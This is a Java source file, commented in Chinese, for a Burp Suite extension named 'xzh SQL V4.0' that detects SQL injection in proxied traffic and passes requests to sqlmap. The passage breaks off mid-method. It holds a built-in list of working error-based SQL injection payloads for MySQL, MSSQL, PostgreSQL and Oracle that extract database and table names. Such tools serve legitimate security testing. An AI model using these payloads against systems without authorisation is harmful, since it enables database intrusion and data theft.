package burp;

import burp.api.montoya.BurpExtension;
import burp.api.montoya.MontoyaApi;
import burp.api.montoya.core.Registration;
import burp.api.montoya.core.ToolSource;
import burp.api.montoya.core.ToolType;
import burp.api.montoya.extension.ExtensionUnloadingHandler;
import burp.api.montoya.http.handler.HttpHandler;
import burp.api.montoya.http.handler.HttpRequestToBeSent;
import burp.api.montoya.http.handler.HttpResponseReceived;
import burp.api.montoya.http.handler.RequestToBeSentAction;
import burp.api.montoya.http.handler.ResponseReceivedAction;
import burp.api.montoya.http.message.HttpRequestResponse;
import burp.api.montoya.http.message.requests.HttpRequest;
import burp.api.montoya.ui.UserInterface;
import burp.api.montoya.ui.contextmenu.ContextMenuEvent;
import burp.api.montoya.ui.contextmenu.ContextMenuItemsProvider;
import burp.api.montoya.ui.contextmenu.MessageEditorHttpRequestResponse;
import burp.api.montoya.ui.editor.EditorOptions;
import burp.api.montoya.ui.editor.HttpRequestEditor;
import burp.api.montoya.ui.editor.HttpResponseEditor;
import burp.core.Scanner;
import burp.sqlmap.SqlmapDialog;
import burp.sqlmap.SqlmapLauncher;
import burp.util.Suffix;

import javax.swing.Box;
import javax.swing.BoxLayout;
import javax.swing.ButtonGroup;
import javax.swing.JButton;
import javax.swing.JCheckBox;
import javax.swing.JComboBox;
import javax.swing.JFileChooser;
import javax.swing.JLabel;
import javax.swing.JMenu;
import javax.swing.JMenuItem;
import javax.swing.JPanel;
import javax.swing.JPopupMenu;
import javax.swing.JRadioButton;
import javax.swing.JScrollPane;
import javax.swing.JSplitPane;
import javax.swing.JTable;
import javax.swing.JTextArea;
import javax.swing.JTextField;
import javax.swing.JComponent;
import javax.swing.SwingUtilities;
import javax.swing.table.TableModel;
import java.awt.BorderLayout;
import java.awt.Color;
import java.awt.Component;
import java.awt.Dimension;
import java.awt.Toolkit;
import java.awt.datatransfer.StringSelection;
import java.awt.event.ActionEvent;
import java.awt.event.ActionListener;
import java.awt.event.FocusEvent;
import java.awt.event.FocusListener;
import java.awt.event.ItemEvent;
import java.awt.event.ItemListener;
import java.awt.event.MouseAdapter;
import java.awt.event.MouseEvent;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Collections;
import java.util.List;
import java.util.Optional;
import java.util.Set;
import java.util.concurrent.LinkedBlockingQueue;
import java.util.concurrent.ThreadFactory;
import java.util.concurrent.ThreadPoolExecutor;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;

/**
 * xzh SQL V4.0（Montoya API）
 *
 *  - 三档检测模式：轻度 / 中度 / 深度，右键可单独指定
 *  - 判据是响应相似度；91 条内置数据库报错规则
 *  - JSON 请求体自己扫描叶子值，嵌套、数组、同名键都能测
 *  - 右键：发送到轻度/中度/深度、选择参数发送到深度检测、发送到 sqlmap
 *  - 域名白名单；sqlmap 命令模板记住（Burp 重启后还在）
 */
public class BurpExtender implements BurpExtension, HttpHandler, ContextMenuItemsProvider, ExtensionUnloadingHandler {

    public static final String NAME = "xzh SQL V4.0";

    private MontoyaApi api;
    private final PluginState state = new PluginState();
    private final SourceTableModel sourceModel = new SourceTableModel();
    private final AttackTableModel attackModel = new AttackTableModel();
    private Scanner scanner;
    private ThreadPoolExecutor scanPool;

    private JSplitPane splitPane;
    private HttpRequestEditor requestViewer;
    private HttpResponseEditor responseViewer;
    private JTextField sqlmapField;

    private Registration tabRegistration;
    private Registration handlerRegistration;
    private Registration menuRegistration;

    // ------------------------------------------------------------------
    // implement BurpExtension
    // ------------------------------------------------------------------

    @Override
    public void initialize(MontoyaApi api) {
        this.api = api;
        api.extension().setName(NAME);
        log("hello xzh sql!");
        log("欢迎使用 " + NAME + "：轻度检测(' 、'' 与数字 -1、-0) / 中度检测(完整策略链) / 深度检测(全量payload，请求量大)");
        log("右键 Send to xzh SQL 可把请求发送到轻度/中度/深度检测，也可以先勾选参数再发送到深度检测；右键\"发送到 sqlmap\"把请求交给 sqlmap");

        // 载入保存过的配置（在 UI 构建前，控件按配置初始化）
        PluginConfig.load(state, api.persistence().preferences());

        // 扫描线程池：核心 2、最大 4、队列 300，满则丢弃并提示
        scanPool = new ThreadPoolExecutor(2, 4, 60L, TimeUnit.SECONDS,
                new LinkedBlockingQueue<Runnable>(300),
                new ThreadFactory() {
                    private final AtomicInteger seq = new AtomicInteger(0);

                    @Override
                    public Thread newThread(Runnable r) {
                        Thread t = new Thread(r, "xzh-sql-scan-" + seq.getAndIncrement());
                        t.setDaemon(true);
                        return t;
                    }
                },
                (r, executor) -> {
                    logThrottled("[xzh SQL] 扫描队列已满，新请求被丢弃");
                });
        scanner = new Scanner(api, state, sourceModel, attackModel);

        handlerRegistration = api.http().registerHttpHandler(this);
        menuRegistration = api.userInterface().registerContextMenuItemsProvider(this);
        buildUi();
        // 深度扫到即停：停下后询问用户是否继续完整流程。
        // 只对右键触发的深度检测弹窗（被动流量不打断，直接停并在 Output 提示）
        state.hitStopHandler = (hitType, source) -> {
            if (!Scanner.RIGHT_CLICK.equals(source)) {
                return false;
            }
            final boolean[] continueFull = {false};
            try {
                SwingUtilities.invokeAndWait(() -> {
                    int r = javax.swing.JOptionPane.showConfirmDialog(splitPane,
                            "深度检测已扫到 " + hitType + "。\n"
                                    + "要继续发完剩余模板（完整流程）吗？\n"
                                    + "选「否」就此停下，可随时右键该记录选「发送到深度检测(完整流程)」。",
                            "xzh SQL 扫到即停",
                            javax.swing.JOptionPane.YES_NO_OPTION,
                            javax.swing.JOptionPane.QUESTION_MESSAGE);
                    continueFull[0] = r == javax.swing.JOptionPane.YES_OPTION;
                });
            } catch (Exception e) {
                return false; // 无头环境 / 用户关闭窗口：按停下处理
            }
            return continueFull[0];
        };
        api.extension().registerUnloadingHandler(this);
    }

    @Override
    public void extensionUnloaded() {
        burp.core.RequestSender.shutdown();
        if (scanPool != null) {
            scanPool.shutdownNow();
        }
        deregister(tabRegistration);
        deregister(menuRegistration);
        deregister(handlerRegistration);
    }

    private static void deregister(Registration r) {
        try {
            if (r != null) {
                r.deregister();
            }
        } catch (Exception ignore) {
            // 插件卸载时注册已失效
        }
    }

    // ------------------------------------------------------------------
    // 界面
    // ------------------------------------------------------------------

    private void buildUi() {
        if (SwingUtilities.isEventDispatchThread()) {
            doBuildUi();
            return;
        }
        try {
            SwingUtilities.invokeAndWait(this::doBuildUi);
        } catch (Exception e) {
            log("[xzh SQL] 界面构建失败: " + e);
        }
    }

    private void doBuildUi() {
        final UserInterface ui = api.userInterface();
        // 主布局：左边两张表 + 请求/响应，右边侧栏
        splitPane = new JSplitPane(JSplitPane.HORIZONTAL_SPLIT);
        JSplitPane splitPanes = new JSplitPane(JSplitPane.VERTICAL_SPLIT);

        Table logTable = new Table(sourceModel);
        JScrollPane scrollPane = new JScrollPane(logTable);

        // 中间两张表：用分割条平分宽度、随窗口拉伸（原 FlowLayout 下表宽固定，右边留一大块空白）
        Table_log2 table = new Table_log2(attackModel);
        JScrollPane pane = new JScrollPane(table);
        JSplitPane tableSplit = new JSplitPane(JSplitPane.HORIZONTAL_SPLIT);
        tableSplit.setLeftComponent(scrollPane);
        tableSplit.setRightComponent(pane);
        tableSplit.setResizeWeight(0.5);
        tableSplit.setContinuousLayout(true);
        JPanel jp = new JPanel(new BorderLayout());
        jp.add(tableSplit, BorderLayout.CENTER);

        // 侧边面板：竖排、按各控件的自然高度排列（GridLayout 会把按钮和输入框全拉成等高，显得又宽又肿）
        JPanel jps = new JPanel();
        jps.setLayout(new BoxLayout(jps, BoxLayout.Y_AXIS));
        JLabel version = new JLabel("版本：" + NAME + "　开发者：Xzh　QQ：1421946905");

        JCheckBox chkbox1 = new JCheckBox("启动插件", state.pluginOn);
        JCheckBox chkbox2 = new JCheckBox("监控Repeater", state.listenRepeater);
        JCheckBox chkbox3 = new JCheckBox("监控Proxy", state.listenProxy);

        // 三档检测模式（单选）
        JLabel modeLabel = new JLabel("检测模式(三选一)：");
        JRadioButton rbLight = new JRadioButton("轻度检测", state.detectMode == PluginState.MODE_LIGHT);
        JRadioButton rbMedium = new JRadioButton("中度检测", state.detectMode == PluginState.MODE_MEDIUM);
        JRadioButton rbDeep = new JRadioButton("深度检测(请求量大)", state.detectMode == PluginState.MODE_DEEP);
        ButtonGroup modeGroup = new ButtonGroup();
        modeGroup.add(rbLight);
        modeGroup.add(rbMedium);
        modeGroup.add(rbDeep);
        // 深度扫到即停：命中（布尔差分/报错回显 md5/时间盲注确证）后不再发剩余模板，停下后问用户是否继续完整流程
        JCheckBox chkStopOnHit = new JCheckBox("深度扫到即停", state.stopOnHit);

        JLabel whiteTip = new JLabel("如果需要多个域名加白请用,隔开");
        JTextField textFieldWhite = new JTextField(state.whiteDomains);
        JLabel blackLabel = new JLabel("参数黑名单(不测试,逗号分隔)");
        JTextField textFieldBlack = new JTextField(state.blackParams);
        // 发包限速：全局每 N 秒发一条 payload（0.5 这类小数也行），等待不计入时间盲注的计时
        JCheckBox chkRate = new JCheckBox("发包限速(每隔N秒发一条payload)", state.rateLimitOn);
        JTextField textFieldRate = new JTextField(rateSecondsText(state.rateDelayMs));
        textFieldRate.setEnabled(state.rateLimitOn);
        JLabel sqlmapLabel = new JLabel("sqlmap命令(%R=请求文件,自动记住)");
        sqlmapField = new JTextField(state.sqlmapCommand);
        JButton browseSqlmap = new JButton("选择sqlmap路径(自动填命令)");

        JButton btnClear = new JButton("清空列表");
        JButton btnRemoveClean = new JButton("删除无漏洞历史");
        JButton btnStop = new JButton("立刻停止");
        JButton btnWhite = new JButton(state.whiteOn ? "关闭白名单" : "启动白名单");
        JButton btnSave = new JButton("保存配置");

        // 报错出库 payload 速查：每个库统一 出当前库名 / 出全部库名(改数字翻页) / 出第一条表名；
        // 格式可选 明文 / URL编码（直接粘到 Burp 请求里）/ JSON字符串（粘到 JSON 值里）
        final JLabel payloadTipLabel = new JLabel("报错注入payload(接参数值后,可改)");
        final JComboBox<String> payloadBox = new JComboBox<String>();
        final JComboBox<String> payloadFormat = new JComboBox<String>(new String[]{
                "明文(手工改包用)", "URL编码(直接粘到Burp请求)", "JSON字符串(粘到JSON值里)"});
        final JTextArea payloadArea = new JTextArea(1, 40);
        payloadArea.setLineWrap(false);
        final JButton btnCopyPayload = new JButton("复制payload");
        final String[][] QUICK_PAYLOADS = {
                {"MySQL 出当前库名",
                        "' and extractvalue(1,concat(0x7e,(select database()))) and '" },
                {"MySQL 出全部库名(改limit 0,1翻页)",
                        "' and (select 1 from (select count(*),concat((select schema_name from information_schema.schemata"
                                + " limit 0,1),0x7e,floor(rand(0)*2))x from information_schema.tables group by x)a) and '" },
                {"MySQL 出当前库第一条表名",
                        "' and extractvalue(1,concat(0x7e,(select table_name from information_schema.tables"
                                + " where table_schema=database() limit 0,1))) and '" },
                {"MSSQL 出当前库名",
                        "' and 1=convert(int,db_name())--" },
                {"MSSQL 出全部库名(改dbid数字翻页)",
                        "' and 1=convert(int,(select name from master..sysdatabases where dbid=1))--" },
                {"MSSQL 出当前库第一条表名",
                        "' and 1=convert(int,(select top 1 name from sysobjects where xtype=0x55))--" },
                {"PostgreSQL 出当前库名",
                        "' and 1=cast((select current_database()) as int)--" },
                {"PostgreSQL 出全部库名(改offset翻页)",
                        "' and 1=cast((select datname from pg_database order by datname limit 1 offset 0) as int)--" },
                {"PostgreSQL 出当前库第一条表名",
                        "' and 1=cast((select table_name from information_schema.tables limit 1 offset 0) as int)--" },
                {"Oracle 出当前库名(即当前用户)",
                        "' and 1=utl_inaddr.get_host_name((select user from dual))--" },
                {"Oracle 出全部库名(改rownum r翻页)",
                        "' and 1=utl_inaddr.get_host_name((select username from (select rownum r,username from all_users)"
                                + " where r=1))--" },
                {"Oracle 出当前用户第一条表名",
                        "' and 1=utl_inaddr.get_host_name((select table_name from (select rownum r,table_name from"
                                + " user_tables) where r=1))--" },
        };
        for (String[] p : QUICK_PAYLOADS) {
            payloadBox.addItem(p[0]);
        }
        final Runnable refreshPayload = () -> {
            String plain = QUICK_PAYLOADS[payloadBox.getSelectedIndex()][1];
            int fmt = payloadFormat.getSelectedIndex();
            payloadArea.setText(fmt == 1 ? urlEncodedPayload(plain) : fmt == 2 ? jsonEscapedPayload(plain) : plain);
        };
        payloadArea.setText(QUICK_PAYLOADS[0][1]);
        payloadBox.addItemListener(e -> {
            if (e.getStateChange() == ItemEvent.SELECTED) {
                refreshPayload.run();
            }
        });
        payloadFormat.addItemListener(e -> {
            if (e.getStateChange() == ItemEvent.SELECTED) {
                refreshPayload.run();
            }
        });
        btnCopyPayload.addActionListener(e -> {
            String text = payloadArea.getText();
            if (text.trim().isEmpty()) {
                return;
            }
            Toolkit.getDefaultToolkit().getSystemClipboard().setContents(new StringSelection(text), null);
            log("[xzh SQL] payload 已复制到剪贴板");
        });
        Box payloadRow = Box.createHorizontalBox();
        payloadRow.add(payloadFormat);
        payloadRow.add(Box.createHorizontalStrut(8));
        payloadRow.add(btnCopyPayload);

        // ---- 事件 ----
        chkbox1.addItemListener(e -> {
            state.pluginOn = chkbox1.isSelected();
            log(state.pluginOn ? "插件xzh SQL启动" : "插件xzh SQL关闭");
        });
        chkbox2.addItemListener(e -> state.listenRepeater = chkbox2.isSelected());
        chkbox3.addItemListener(e -> state.listenProxy = chkbox3.isSelected());

        ItemListener modeListener = e -> {
            if (e.getStateChange() != ItemEvent.SELECTED) {
                return;
            }
            if (e.getItem() == rbLight) {
                state.detectMode = PluginState.MODE_LIGHT;
                log("[xzh SQL] 轻度检测：' 、''，纯数字追加 -1、-0");
            } else if (e.getItem() == rbMedium) {
                state.detectMode = PluginState.MODE_MEDIUM;
                log("[xzh SQL] 中度检测：自动走完所有策略链（字符/数字/order by/布尔/报错PoC）");
            } else if (e.getItem() == rbDeep) {
                state.detectMode = PluginState.MODE_DEEP;
                log("[xzh SQL] 深度检测：只发深度模板全集（基准探针/布尔真假对/报错回显/四种库时间盲注/宽字节），"
                        + "每个参数 48 个请求，全部发送；不含轻度、中度的 payload");
            }
        };
        rbLight.addItemListener(modeListener);
        rbMedium.addItemListener(modeListener);
        rbDeep.addItemListener(modeListener);

        chkStopOnHit.addItemListener(e -> {
            state.stopOnHit = chkStopOnHit.isSelected();
            persist(null);
        });

        btnClear.addActionListener(e -> {
            try {
                sourceModel.clear();
                attackModel.clear();
            } finally {
                // 清空 = 全部从头来：「立刻停止」卡住的开关也一并复位。否则停止状态下清空列表后，
                // 新流量会在扫描入口被静默丢弃，看起来就像"清空后包进不来了"
                state.clearAll();
                if (state.stopAll) {
                    state.stopAll = false;
                    btnStop.setText("立刻停止");
                    log("[xzh SQL] 列表已清空，扫描已从停止状态恢复");
                } else {
                    log("[xzh SQL] 列表已清空");
                }
            }
        });

        // 删掉"扫描完但什么都没命中"的历史行（状态是 xx end! 且不带类型的），有命中的留下
        btnRemoveClean.addActionListener(e -> {
            int n = sourceModel.removeClean();
            log("[xzh SQL] 已删除 " + n + " 条无漏洞记录");
        });

        // 全局停止/恢复：正在跑的扫描在当前请求返回后停下（在途的 HTTP 请求没法中途掐断），
        // 排队中的扫描任务直接撤掉，新提交的扫描也不开始
        btnStop.addActionListener(e -> {
            if (!state.stopAll) {
                state.stopAll = true;
                scanPool.getQueue().clear();
                btnStop.setText("恢复扫描");
                log("[xzh SQL] 已停止全部扫描（当前正在发的那条请求返回后即停），再点一次「恢复扫描」继续");
            } else {
                state.stopAll = false;
                btnStop.setText("立刻停止");
                log("[xzh SQL] 恢复扫描");
            }
        });

        btnWhite.addActionListener(e -> {
            if (btnWhite.getText().equals("启动白名单")) {
                btnWhite.setText("关闭白名单");
                state.whiteDomains = textFieldWhite.getText();
                state.whiteOn = true;
                textFieldWhite.setEditable(false);
                textFieldWhite.setForeground(Color.GRAY);
            } else {
                btnWhite.setText("启动白名单");
                state.whiteOn = false;
                textFieldWhite.setEditable(true);
                theme(ui, textFieldWhite);
            }
            persist(null);
        });

        btnSave.addActionListener(e -> {
            if (state.whiteOn) {
                state.whiteDomains = textFieldWhite.getText();
            }
            state.blackParams = textFieldBlack.getText();
            state.rateLimitOn = chkRate.isSelected();
            if (state.rateLimitOn) {
                long ms = parseRateSeconds(textFieldRate.getText());
                if (ms > 0) {
                    state.rateDelayMs = ms;
                    textFieldRate.setText(rateSecondsText(ms));
                } else {
                    log("[xzh SQL] 发包间隔无效（填 0.05 ~ 60 的秒数，如 0.5 / 1），保持 "
                            + rateSecondsText(state.rateDelayMs) + " 秒");
                }
            }
            String typed = sqlmapField.getText().trim();
            // 清空命令框点保存 = 恢复默认命令
            state.sqlmapCommand = typed.isEmpty() ? SqlmapLauncher.DEFAULT_TEMPLATE : typed;
            if (typed.isEmpty()) {
                sqlmapField.setText(state.sqlmapCommand);
            }
            persist("[xzh SQL] 配置已保存");
        });

        // 限速开关：切换即时生效并记住；间隔输入框回车 / 失焦就保存
        chkRate.addItemListener(e -> {
            state.rateLimitOn = chkRate.isSelected();
            textFieldRate.setEnabled(state.rateLimitOn);
            if (state.rateLimitOn) {
                long ms = parseRateSeconds(textFieldRate.getText());
                if (ms > 0) {
                    state.rateDelayMs = ms;
                }
            }
            persist(null);
        });
        ActionListener saveRate = e -> {
            if (!state.rateLimitOn) {
                return;
            }
            long ms = parseRateSeconds(textFieldRate.getText());
            if (ms > 0 && ms != state.rateDelayMs) {
                state.rateDelayMs = ms;
                textFieldRate.setText(rateSecondsText(ms));
                persist("[xzh SQL] 发包间隔已保存: 每 " + rateSecondsText(ms) + " 秒发一条");
            }
        };
        textFieldRate.addActionListener(saveRate);
        textFieldRate.addFocusListener(new FocusListener() {
            @Override
            public void focusGained(FocusEvent e) {
                // 无需处理
            }

            @Override
            public void focusLost(FocusEvent e) {
                saveRate.actionPerformed(null);
            }
        });

        // 选 sqlmap 的路径（sqlmap.py 或它所在的目录），自动填出命令模板并记住
        browseSqlmap.addActionListener(e -> {
            JFileChooser chooser = new JFileChooser();
            chooser.setDialogTitle("选择 sqlmap.py（或它所在的目录）");
            chooser.setFileSelectionMode(JFileChooser.FILES_AND_DIRECTORIES);
            if (chooser.showOpenDialog(jps) != JFileChooser.APPROVE_OPTION) {
                return;
            }
            String cmd = SqlmapLauncher.commandForPath(
                    SqlmapLauncher.os(System.getProperty("os.name", "")), chooser.getSelectedFile().getAbsolutePath());
            if (cmd == null) {
                log("[xzh SQL] 选中的位置里没有找到 sqlmap.py / sqlmap / sqlmap.exe");
                return;
            }
            sqlmapField.setText(cmd);
            state.sqlmapCommand = cmd;
            persist("[xzh SQL] sqlmap 命令已保存: " + cmd);
        });

        // sqlmap 命令：回车或失焦就保存，下次打开 Burp 还在
        ActionListener saveSqlmap = e -> {
            String cmd = sqlmapField.getText().trim();
            if (!cmd.isEmpty() && !cmd.equals(state.sqlmapCommand)) {
                state.sqlmapCommand = cmd;
                persist("[xzh SQL] sqlmap 命令已保存");
            }
        };
        sqlmapField.addActionListener(saveSqlmap);
        sqlmapField.addFocusListener(new FocusListener() {
            @Override
            public void focusGained(FocusEvent e) {
                // 无需处理
            }

            @Override
            public void focusLost(FocusEvent e) {
                saveSqlmap.actionPerformed(null);
            }
        });

        jps.add(version);
        jps.add(chkbox1);
        jps.add(chkbox2);
        jps.add(chkbox3);
        jps.add(modeLabel);
        jps.add(rbLight);
        jps.add(rbMedium);
        jps.add(rbDeep);
        jps.add(chkStopOnHit);
        jps.add(btnClear);
        jps.add(btnRemoveClean);
        jps.add(btnStop);
        jps.add(whiteTip);
        jps.add(textFieldWhite);
        jps.add(btnWhite);
        jps.add(blackLabel);
        jps.add(textFieldBlack);
        jps.add(chkRate);
        jps.add(textFieldRate);
        jps.add(sqlmapLabel);
        jps.add(sqlmapField);
        jps.add(browseSqlmap);
        jps.add(btnSave);
        jps.add(payloadTipLabel);
        jps.add(payloadBox);
        jps.add(payloadRow);
        jps.add(payloadArea);
        // 竖排统一规格：全部靠左、宽度拉满；输入框/下拉/按钮/单行预览统一行高（输入框自然高度再放宽一点，不那么挤），
        // 每行高度封顶（否则 BoxLayout 会把多余空间摊到某一行上，出现大空隙），剩余空间全部留给底部 glue
        int rowH = textFieldWhite.getPreferredSize().height + 8;
        for (Component c : jps.getComponents()) {
            if (!(c instanceof JComponent)) {
                continue;
            }
            JComponent jc = (JComponent) c;
            jc.setAlignmentX(Component.LEFT_ALIGNMENT);
            boolean control = c instanceof JTextField || c instanceof JTextArea || c instanceof JButton
                    || c instanceof JComboBox || c instanceof JPanel;
            int h = control ? rowH : jc.getPreferredSize().height;
            if (control) {
                jc.setPreferredSize(new Dimension(jc.getPreferredSize().width, h));
            }
            jc.setMaximumSize(new Dimension(Integer.MAX_VALUE, h));
        }
        jps.add(Box.createVerticalGlue());

        // 请求/响应编辑器：左右并排，对照着看（原来的 Tab 式要来回切换）
        requestViewer = ui.createHttpRequestEditor(EditorOptions.READ_ONLY);
        responseViewer = ui.createHttpResponseEditor(EditorOptions.READ_ONLY);
        JLabel requestLabel = new JLabel("Request");
        JLabel responseLabel = new JLabel("Response");
        JPanel requestPane = new JPanel(new BorderLayout());
        requestPane.add(requestLabel, BorderLayout.NORTH);
        requestPane.add(requestViewer.uiComponent(), BorderLayout.CENTER);
        JPanel responsePane = new JPanel(new BorderLayout());
        responsePane.add(responseLabel, BorderLayout.NORTH);
        responsePane.add(responseViewer.uiComponent(), BorderLayout.CENTER);
        JSplitPane editorSplit = new JSplitPane(JSplitPane.HORIZONTAL_SPLIT);
        editorSplit.setLeftComponent(requestPane);
        editorSplit.setRightComponent(responsePane);
        editorSplit.setResizeWeight(0.5);
        editorSplit.setContinuousLayout(true);

        splitPanes.setLeftComponent(jp);
        splitPanes.setRightComponent(editorSplit);
        splitPanes.setResizeWeight(0.75); // 窗口竖向变高时优先给两张表
        splitPane.setLeftComponent(splitPanes);
        splitPane.setRightComponent(jps);
        splitPane.setResizeWeight(1.0);   // 窗口横向变宽时优先给表区，侧栏保持自然宽度
        splitPane.setDividerLocation(1000);

        theme(ui, splitPane, logTable, scrollPane, pane, jp, jps, version, chkbox1, chkbox2, chkbox3,
                modeLabel, rbLight, rbMedium, rbDeep, chkStopOnHit, btnClear, btnRemoveClean, btnStop, whiteTip, textFieldWhite,
                btnWhite, blackLabel, textFieldBlack, chkRate, textFieldRate,
                sqlmapLabel, sqlmapField, browseSqlmap, btnSave, table,
                payloadTipLabel, payloadBox, payloadFormat, payloadRow, payloadArea, btnCopyPayload,
                requestLabel, responseLabel, requestPane, responsePane, editorSplit);
        if (state.whiteOn) {
            textFieldWhite.setForeground(Color.GRAY);
        }

        tabRegistration = ui.registerSuiteTab("xzh SQL", splitPane);
    }

    private void theme(UserInterface ui, Component... components) {
        for (Component c : components) {
            try {
                ui.applyThemeToComponent(c);
            } catch (Exception ignore) {
                // 主题应用失败不影响功能
            }
        }
    }

    /**
     * 明文 payload → 粘到 Burp 请求 URL 里的写法：空格、引号、井号、加号这些会破坏请求的字符做百分号编码，
     * 其余（括号、逗号、等号、星号）保留原文，保持可读
     */
    private static String urlEncodedPayload(String plain) {
        StringBuilder sb = new StringBuilder(plain.length() + 16);
        for (byte b : plain.getBytes(StandardCharsets.UTF_8)) {
            int c = b & 0xff;
            boolean safe = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9')
                    || c == '-' || c == '_' || c == '.' || c == '~' || c == '(' || c == ')' || c == ','
                    || c == '=' || c == '>' || c == '<' || c == '*';
            if (safe) {
                sb.append((char) c);
            } else {
                sb.append('%').append(String.format("%02X", c));
            }
        }
        return sb.toString();
    }

    /** 明文 payload → 粘到 JSON 字符串值里的写法：反斜杠和双引号转义（单引号在 JSON 里不用转义） */
    private static String jsonEscapedPayload(String plain) {
        return plain.replace("\\", "\\\\").replace("\"", "\\\"");
    }

    /** 限速间隔 毫秒 → 秒文本（1000 → "1"，500 → "0.5"） */
    private static String rateSecondsText(long ms) {
        double s = ms / 1000.0;
        return s == (long) s ? String.valueOf((long) s) : String.valueOf(s);
    }

    /** 限速间隔 秒文本 → 毫秒；非法或超出 0.05~60 秒返回 -1 */
    private static long parseRateSeconds(String text) {
        try {
            double s = Double.parseDouble(text.trim());
            if (s >= 0.05 && s <= 60) {
                return (long) Math.round(s * 1000);
            }
        } catch (Exception ignore) {
            // 不是数字按无效处理
        }
        return -1;
    }

    /** 把当前配置写进 Burp 的偏好存储（插件重载、Burp 重启后都还在） */
    private void persist(String message) {
        try {
            PluginConfig.save(state, api.persistence().preferences());
            if (message != null) {
                log(message);
            }
        } catch (Exception e) {
            log("[xzh SQL] 配置保存失败: " + e);
        }
    }

    // ------------------------------------------------------------------
    // implement HttpHandler：Proxy / Repeater 的响应
    // ------------------------------------------------------------------

    @Override
    public RequestToBeSentAction handleHttpRequestToBeSent(HttpRequestToBeSent requestToBeSent) {
        return RequestToBeSentAction.continueWith(requestToBeSent);
    }

    @Override
    public ResponseReceivedAction handleHttpResponseReceived(HttpResponseReceived response) {
        try {
            onHttpResponse(response);
        } catch (Exception e) {
            log("[xzh SQL] 处理响应失败: " + e);
        }
        return ResponseReceivedAction.continueWith(response);
    }

    private void onHttpResponse(HttpResponseReceived response) {
        if (!state.pluginOn) {
            return;
        }
        ToolSource source = response.toolSource();
        if (source == null) {
            return;
        }
        boolean proxy = state.listenProxy && source.isFromTool(ToolType.PROXY);
        boolean repeater = state.listenRepeater && source.isFromTool(ToolType.REPEATER);
        if (!proxy && !repeater) {
            return;
        }
        HttpRequest req = response.initiatingRequest();
        if (req == null) {
            return;
        }
        // 便宜的前置过滤：静态资源不拷贝、不提交
        try {
            if (Suffix.isStatic(req.pathWithoutQuery())) {
                return;
            }
        } catch (Exception ignore) {
            // 请求畸形时交给扫描流程处理
        }
        // 回调里的消息对象不能留到回调之外用，拷贝一份再交给扫描线程
        HttpRequestResponse message = HttpRequestResponse.httpRequestResponse(
                req.copyToTempFile(), response.copyToTempFile());
        submit(message, proxy ? "Proxy" : "Repeater", -1, null);
    }

    private void submit(final HttpRequestResponse messageInfo, final String source, final int mode,
                        final Set<String> onlyParams) {
        submit(messageInfo, source, mode, onlyParams, false);
    }

    private void submit(final HttpRequestResponse messageInfo, final String source, final int mode,
                        final Set<String> onlyParams, final boolean deepFullFlow) {
        try {
            // 菜单事件里的消息对象不留到回调之外用：拷贝一份再交给扫描线程
            HttpRequestResponse taken;
            try {
                taken = messageInfo.copyToTempFile();
            } catch (Exception ignore) {
                taken = messageInfo;
            }
            final HttpRequestResponse copy = taken;
            scanPool.execute(() -> scanner.scan(copy, source, mode, onlyParams, deepFullFlow));
        } catch (Exception e) {
            log("[xzh SQL] 提交扫描失败: " + e);
        }
    }

    // ------------------------------------------------------------------
    // implement ContextMenuItemsProvider：右键菜单
    // ------------------------------------------------------------------

    @Override
    public List<Component> provideMenuItems(ContextMenuEvent event) {
        try {
            // 注意：不要按 toolSource 过滤（旧版在这里过滤 PROXY/REPEATER，Burp 2025 里
            // HTTP 历史等很多右键位置的 toolSource 不再是这两个值，整个菜单会消失）。
            // 只要本次右键带着请求消息，就出菜单。
            List<HttpRequestResponse> messages = event.selectedRequestResponses();
            if (messages == null || messages.isEmpty()) {
                // 在 Repeater 等消息编辑器里右键时，selectedRequestResponses 是空的，要从消息编辑器拿
                Optional<MessageEditorHttpRequestResponse> editor = event.messageEditorRequestResponse();
                if (!editor.isPresent()) {
                    return Collections.emptyList();
                }
                messages = Collections.singletonList(editor.get().requestResponse());
            }
            return buildMenu(new ArrayList<HttpRequestResponse>(messages));
        } catch (Exception e) {
            // 这里出任何异常 Burp 都不会再显示菜单，记到 Output 里才查得到
            log("[xzh SQL] 生成右键菜单失败: " + e);
            api.logging().logToError("[xzh SQL] 生成右键菜单失败", e);
            return Collections.emptyList();
        }
    }

    /** 组出「Send to xzh SQL」子菜单和「发送到 sqlmap」 */
    private List<Component> buildMenu(final List<HttpRequestResponse> messages) {
        // sqlmap 只需要请求的原始字节：在事件回调里就读出来，点菜单项时不再依赖事件里的对象
        final List<byte[]> sqlmapRequests = new ArrayList<byte[]>();
        final List<String> sqlmapHosts = new ArrayList<String>();
        for (HttpRequestResponse m : messages) {
            try {
                if (m != null && m.request() != null) {
                    sqlmapRequests.add(m.request().toByteArray().getBytes());
                    sqlmapHosts.add(hostOf(m.request()));
                }
            } catch (Exception e) {
                log("[xzh SQL] 读取请求失败，已跳过: " + e);
            }
        }

        // 子菜单：Send to xzh SQL → 轻度 / 中度 / 深度，只对本次发送生效
        JMenu sub = new JMenu("Send to xzh SQL");
        sub.add(sendItem("轻度检测", PluginState.MODE_LIGHT, messages));
        sub.add(sendItem("中度检测", PluginState.MODE_MEDIUM, messages));
        sub.add(sendItem("深度检测(请求量大)", PluginState.MODE_DEEP, messages));
        sub.addSeparator();
        sub.add(pickItem(messages));

        JMenuItem sqlmapItem = new JMenuItem("发送到 sqlmap");
        sqlmapItem.addActionListener(e -> sendToSqlmap(sqlmapRequests, sqlmapHosts));
        theme(api.userInterface(), sub, sqlmapItem);
        return Arrays.asList(sub, sqlmapItem);
    }

    /** 手动选择参数 → 深度检测 */
    private JMenuItem pickItem(final List<HttpRequestResponse> messages) {
        JMenuItem item = new JMenuItem("选择参数发送到深度检测...");
        item.addActionListener(e -> pickAndSubmitDeep(messages));
        return item;
    }

    /** 弹参数勾选对话框，把勾选的参数提交到深度检测（Burp 右键菜单与左表右键共用） */
    private void pickAndSubmitDeep(final List<HttpRequestResponse> messages) {
        if (!state.pluginOn) {
            log("插件xzh SQL关闭状态！");
            return;
        }
        if (messages == null || messages.isEmpty()) {
            return;
        }
        List<HttpRequestResponse> usable = withResponse(messages);
        if (usable.isEmpty()) {
            return;
        }
        List<ParamDialog.Pick> picks = ParamDialog.choose(splitPane, api.userInterface(), usable);
        if (picks == null) {
            return; // 取消
        }
        int params = 0;
